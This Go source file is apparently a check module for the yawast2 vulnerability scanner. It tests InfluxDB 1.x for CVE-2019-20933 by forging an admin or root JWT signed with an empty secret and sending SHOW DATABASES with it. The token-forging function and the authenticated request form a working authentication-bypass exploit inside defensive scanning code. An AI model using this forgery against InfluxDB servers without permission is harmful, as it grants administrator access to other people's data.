package apps

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/url"
	"strconv"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(InfluxDB{}) }

const ruleInfluxJWT = "app.influxdb.cve-2019-20933"

// influxUsers are user names the token names; InfluxDB must have one.
var influxUsers = []string{"admin", "root"}

// InfluxDB checks InfluxDB 1.x for CVE-2019-20933 (before 1.7.6): with
// authentication on and no shared secret configured, it accepts a JWT
// signed with an empty secret, so anyone acts as any user, administrators
// included (read and write every database, create users).
//
// It reads /ping (InfluxDB names its version in X-Influxdb-Version; where
// that doesn't rule it out), confirms /query refuses an anonymous SHOW
// DATABASES, then sends it with a JWT naming admin (and root), signed with
// an empty secret: the database list returned is the finding. Read only.
// Validated on 1.6.6 and 1.7.6 in test/labs/influxdb.
type InfluxDB struct{}

func (InfluxDB) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.influxdb",
		Name: "InfluxDB JWT with an empty secret (CVE-2019-20933)",
		Description: "On InfluxDB 1.x, sends SHOW DATABASES with a JWT naming admin signed with an empty secret, after " +
			"an anonymous one is refused: the list returned means anyone can act as any user. Read only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "influxdb", "go", "auth"},
		Rules:         []string{ruleInfluxJWT},
	}
}

// influxToken is an HS256 JWT for user, signed with an empty secret.
func influxToken(user string) string {
	enc := base64.RawURLEncoding.EncodeToString
	head, _ := json.Marshal(map[string]string{"alg": "HS256", "typ": "JWT"})
	claims, _ := json.Marshal(map[string]any{"username": user, "exp": time.Now().Add(time.Hour).Unix()})
	signing := enc(head) + "." + enc(claims)
	mac := hmac.New(sha256.New, nil)
	mac.Write([]byte(signing))
	return signing + "." + enc(mac.Sum(nil))
}

func (InfluxDB) Run(ctx context.Context, env *engine.Env) error {
	ping, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/ping"}).String())
	if err != nil {
		return nil
	}
	version := ping.Response.Header.Get("X-Influxdb-Version")
	if version == "" {
		return nil
	}
	if pv, ok := versions.ParseVersion(version); ok {
		fixed, _ := versions.ParseVersion("1.7.6")
		if versions.Compare(pv, fixed) >= 0 {
			env.Note("InfluxDB " + version + " is 1.7.6 or later: CVE-2019-20933 not tried")
			return nil
		}
	}
	query := env.Target.ResolveReference(&url.URL{Path: "/query", RawQuery: "q=SHOW+DATABASES"}).String()
	plain, err := env.HTTP.Get(ctx, query)
	if err != nil || plain.Response.StatusCode == http.StatusOK {
		return nil // authentication off, or unreachable: no bypass to show
	}
	for _, user := range influxUsers {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, query, nil)
		if err != nil {
			return nil
		}
		token := influxToken(user)
		req.Header.Set("Authorization", "Bearer "+token)
		ex, err := env.HTTP.Do(req)
		if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte(`"databases"`)) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = "Authorization: Bearer " + token
		ev.Highlight = `"databases"`
		ev.Data = map[string]string{"user": user, "version": version, "shown": "SHOW DATABASES, refused anonymously (" +
			strconv.Itoa(plain.Response.StatusCode) + "), answered for a JWT naming " + user + " signed with an empty secret"}
		env.Emit(finding.Finding{RuleID: ruleInfluxJWT, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: query, Method: http.MethodGet, Parameter: "Authorization", ParameterIn: "header"},
			Evidence: ev})
		return nil
	}
	return nil
}
